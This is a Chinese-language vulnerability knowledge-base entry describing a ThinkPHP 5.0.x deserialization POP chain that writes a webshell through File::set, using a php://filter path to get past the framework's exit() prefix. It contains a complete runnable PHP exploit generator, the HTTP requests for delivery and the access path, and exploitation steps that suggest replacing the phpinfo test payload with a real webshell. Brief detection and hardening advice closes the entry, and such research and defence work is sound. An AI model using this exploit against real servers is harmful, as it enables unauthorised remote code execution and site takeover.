---
id: web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell
title: ThinkPHP 5.0.x 反序列化 POP 链：Windows→Pivot→Model::toArray append→HasOne/Query→Output::__call→Memcached::write→File::set 写 Webshell（php://filter 绕过 exit）
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp50-windows-model-output-file-cache-pop-chain
aliases:
- ThinkPHP 5.0 反序列化
- TP5.0 POP 链
- Windows removeFiles file_exists 触发 __toString
- Pivot toArray append getError
- Output __call block write
- File set file_put_contents webshell
- php://filter 死亡绕过
tags:
- php
- thinkphp
- deserialization
- pop-chain
- magic-method
- file-write
- webshell
- php-filter
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: ThinkPHP 5.0.x（原文审计版本 5.0.24）
verification:
  verified_by: verifier-V809
  verified_at: '2026-11-15T09:50:45+08:00'
  notes: 已对照原文与全部47张本地截图核对：Windows::__destruct/removeFiles→Pivot __toString→toArray append(getError)→getRelationData(parent)→Output::__call(styles)→block/writeln/write→Memcached::write→File::set/setTagItem→php://filter 写 webshell 全链与 EXP 对象图、payload 前缀、生成文件名 a.php3b58a9545013e88c7186db11bb158c44.php、phpinfo 执行截图一致；已修正检测规则中 base64 与前缀表述。原文另有 9 张 jsdelivr/空外链图未随文抓取，相关代码点已由本地截图与正文覆盖。未实际执行 EXP
---

## 一句话结论

ThinkPHP 5.0.x 内置类可串成反序列化 POP 链直达任意文件写入：`think\process\pipes\Windows::__destruct` → `removeFiles()` 对 `$files` 元素调用 `file_exists()` 触发 `Pivot` 的 `__toString()` → `Model::toArray()` 处理 `append` 时用可控 `getError()` 返回 `HasOne` 并让 `getRelationData()` 返回可控的 `Output` → `Output::__call('getAttr')` → `block/writeln/write` → `Memcached::write` → `File::set()` 的 `file_put_contents()`；把缓存 `path` 选项设为 `php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode/resource=...` 即可洗掉框架强加的 `<?php //… exit();?>` 前缀，把 `<?php phpinfo();?>` 之类的 payload 落到 Web 目录执行。

## 原理

链路每一跳的可控点：

1. **入口 `Windows::__destruct`**：`__destruct()` 调 `close()` 与 `removeFiles()`；`removeFiles()` 遍历私有属性 `$files`，对每个元素执行 `file_exists($filename)` 与 `unlink()`。反序列化可绕过构造函数直接给私有属性赋值；把元素设为对象，`file_exists()` 的字符串转换会触发该对象的 `__toString()`。
2. **`Pivot::__toString`**：`Pivot extends Model`（`Model` 是抽象类，必须用子类实例化）。`Model::__toString()` 调 `toJson()`，`toJson()` 调 `toArray()`。
3. **`Model::toArray()` 的 append 分支**：`$append` 可控时进入 `foreach ($this->append as $key => $name)`；`$name` 不是数组且不含 `.` 时执行 `$relation = Loader::parseName($name, 1, false)`，若 `method_exists($this, $relation)` 则 `$modelRelation = $this->$relation()`、`$value = $this->getRelationData($modelRelation)`。选择 `$name = getError`，`getError()` 返回可控的 `$this->error`，于是 `$modelRelation` 可控。
4. **`getRelationData()` 让 `$value` 可控**：当 `$modelRelation` 满足 `isSelfRelation()` 为假、`getModel()` 的返回类与 `$this->parent` 同类时，`$value = $this->parent`。`HasOne extends OneToOne extends Relation` 提供 `isSelfRelation()`/`getModel()`；`Relation::getModel()` 返回 `$this->query->getModel()`，`Query::getModel()` 返回 `$this->model`。将 `Query->model` 与 `Model->parent` 都设为同一个 `Output` 实例即可满足。
5. **触发 `__call`**：`toArray()` 里 `$item[$key] = $value ? $value->getAttr($attr) : null;`。`Output` 没有 `getAttr()`，触发 `Output::__call('getAttr', [$attr])`。
6. **`Output::__call` → 写入**：若 `$value` 的 `styles` 数组包含 `getAttr`，则 `array_unshift($args, $method)` 后 `call_user_func_array([$this, 'block'], $args)`；`block()` → `writeln()` → `write()`，最终执行 `$this->handle->write($messages, $newline, $type)`。把 `handle` 设为 `think\session\driver\Memcached`，其 `write()` 会执行 `$this->handler->set($name, $value, $expire)`；再把 `handler` 设为 `think\cache\driver\File`，即到达 `File::set()` 的 `file_put_contents()`。
7. **`File::set` 与死亡绕过**：`File::set()` 先 `serialize($value)`，再写 `"<?php\n//" . sprintf('%012d', $expire) . "\n exit();?>\n" . $data`。`$value` 在链中固定为布尔 `true`，无法直接控制内容；但 `tag` 非空且目标文件不存在时会调用 `setTagItem($filename)`，第二次 `set()` 把 `$filename`（即 `path` 选项拼出的 php://filter 字符串）作为 `$value` 写回，文件名变成 `path` 前缀 + `md5(tag_md5(tag))` + `.php`。
   `File::getCacheKey()` 用 `$options['path']`、`prefix`、`cache_subdir` 拼文件名，全部可控；把 `path` 设为 `php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode/resource=xxxPD9waHAgcGhwaW5mbygpOz8+/../a.php`，写入数据流经 iconv 与 base64-decode 过滤器：框架强加的 `<?php //000… exit();?>` 包装被转换/丢弃，路径中嵌入的 `PD9waHAgcGhwaW5mbygpOz8+` 解码为 `<?php phpinfo();?>`（原文用 `xxx` 补齐有效 base64 字符数到 4 的倍数，最终文件前会有少量乱码字节，不影响 PHP 标签执行）。资源 `xxxPD9…/../a.php` 规范化后落到 `a.php`，配合二次写入的文件名得到 `a.php<md5(tag_md5("1"))>.php`。
8. **结果**：`file_put_contents` 通过 php://filter 在 Web 可写目录生成可执行 PHP 文件；原文使用 `<?php phpinfo();?>` 验证，访问生成文件返回 phpinfo 页面，证明写入与执行成立。

## 触发条件

- 应用运行在 ThinkPHP 5.0.x（原文审计 5.0.24），框架类可自动加载。
- 存在用户可控的反序列化入口（`unserialize()`、缓存/会话反序列化、以及可触发同一 POP 链的 Phar 反序列化等）；原文在控制器里手工写入 `unserialize(base64_decode($_GET['a']))` 作为测试 sink。
- PHP 允许 `php://filter` 与 iconv/base64 过滤器（默认开启）。
- Web 运行账户对缓存/目标目录有写权限，且生成的文件位于可访问的 Web 路径。

## 利用步骤

1. 确认反序列化 sink 与参数（本篇为 `?a=<base64>`，控制器中 `unserialize(base64_decode($_GET['a']))`）。
2. 按对象图构造 EXP：`Windows.files=[Pivot]`；`Pivot.append=['1'=>'getError']`、`Pivot.error=HasOne`、`Pivot.parent=Output`；`HasOne.selfRelation=0`、`HasOne.bindAttr=['xxx']`、`HasOne.query=Query`；`Query.model=Output`；`Output.styles=['getAttr']`、`Output.handle=Memcached`；`Memcached.handler=File`；`File.options` 设置 `expire=0`、`cache_subdir='0'`、`prefix='0'`、`path=php://filter/...`、`data_compress=false`，`File.tag='1'`。
3. 生成 `base64_encode(serialize($windows))`，作为 `a` 参数发送。
4. 文件被写入 `public/`（由 `path` 的资源部分决定目录）下，文件名形如 `a.php` + `md5(tag_md5("1"))` + `.php`；原文实测为 `a.php3b58a9545013e88c7186db11bb158c44.php`。
5. 访问该文件执行 PHP（原文 `<?php phpinfo();?>` 返回 phpinfo）；实际利用时替换为目标 WebShell 内容并注意绕过 `exit` 的 payload 编码。

## PoC

EXP 生成器（对象属性与原文 EXP 等价，可独立运行）：

```php
<?php
namespace think\process\pipes { abstract class Pipes {} class Windows extends Pipes { private $files; function __construct($f){ $this->files=[$f]; } } }
namespace think { abstract class Model { protected $append; protected $error; protected $parent;
  function __construct($parent,$error){ $this->append=['1'=>'getError']; $this->parent=$parent; $this->error=$error; } } }
namespace think\model { class Pivot extends \think\Model {} }
namespace think\model\relation { abstract class OneToOne { protected $selfRelation; protected $bindAttr; protected $query;
  function __construct($query){ $this->selfRelation=0; $this->query=$query; $this->bindAttr=['xxx']; } } class HasOne extends OneToOne {} }
namespace think\db { class Query { protected $model; function __construct($m){ $this->model=$m; } } }
namespace think\console { class Output { protected $styles; private $handle;
  function __construct($h){ $this->styles=['getAttr']; $this->handle=$h; } } }
namespace think\session\driver { class Memcached { protected $handler; function __construct($h){ $this->handler=$h; } } }
namespace think\cache\driver { class File { protected $options; protected $tag;
  function __construct(){ $this->options=[
      'expire'=>0, 'cache_subdir'=>'0', 'prefix'=>'0',
      'path'=>'php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode/resource=xxxPD9waHAgcGhwaW5mbygpOz8+/../a.php',
      'data_compress'=>false]; $this->tag='1'; } } }
namespace {
  $file   = new \think\cache\driver\File();
  $mc     = new \think\session\driver\Memcached($file);
  $output = new \think\console\Output($mc);
  $query  = new \think\db\Query($output);
  $hasOne = new \think\model\relation\HasOne($query);
  $pivot  = new \think\model\Pivot($output, $hasOne);
  $win    = new \think\process\pipes\Windows($pivot);
  echo base64_encode(serialize($win));
}
```

请求与访问：

```http
GET /public/index.php?a=<上一步输出的 base64> HTTP/1.1
Host: target
```

```text
# 写入后访问（文件名 = a.php + md5(tag_md5("1")) + .php）
GET /public/a.php3b58a9545013e88c7186db11bb158c44.php
```

原文以该 EXP 生成的 payload 打入本地 ThinkPHP 5.0.24，`public/` 下出现 `a.php3b58…php`，访问返回 PHP 7.3.4 的 phpinfo 页面。

## 变体与关联

- 变体：无显式 `unserialize()` sink 时，可把同一 payload 封装成 Phar（`phar://` 触发反序列化），配合文件上传/文件操作进入同链；见 `web-php-deserialization-kitecms-phar-is-dir-upload-path-thinkphp5-rce`。
- 变体：`File::set` 的 php://filter 死亡绕过可替换 payload 编码；也可用其他 cache/session driver 的 `set`/`write` 方法作为落地点。
- 关联：ThinkPHP 5.1 的 `Windows→Pivot/Conversion→Request::__call→isAjax→param→filterValue` RCE 链是不同版本的不同跳板：`web-php-deserialization-thinkphp51-windows-conversion-request-isajax-filtervalue-rce`。
- 关联：ThinkPHP 6/8 的 `Model::__destruct`/`ResourceRegister` 等链：`web-php-deserialization-thinkphp6-model-destruct-tostring-chain`、`web-php-deserialization-thinkphp8-resourceregister-pivot-jsonvalue-withattr-rce`。
- 边界：ThinkPHP 版本不在 5.0.x、反序列化不可达、`php://filter` 被禁用、目标目录不可写时该链不成立。

## 检测与防御

- 开发：禁止对用户输入调用 `unserialize()`；需要序列化时使用 JSON；会话/缓存数据加签或加密，不使用可被用户控制的类名。
- 加固：升级到修复版本；限制 `php://filter` 写入路径（如禁用危险 stream wrapper、open_basedir）；Web 目录与缓存目录分离，缓存目录禁止 PHP 解析。
- 检测：请求参数中出现长 base64，其解码内容以 `O:27:"think\process\pipes\Windows"`（base64 前缀 `TzoyNzoidGhpbmtccHJvY2Vzc1xwaXBlc1xXaW5kb3dz`）等序列化类名开头；`php://filter` 出现在文件写入路径；Web 目录新增陌生 `.php` 文件并随即被访问；`file_put_contents` 写入内容以 `<?php //` + 12 位数字 + `exit();?>` 开头。
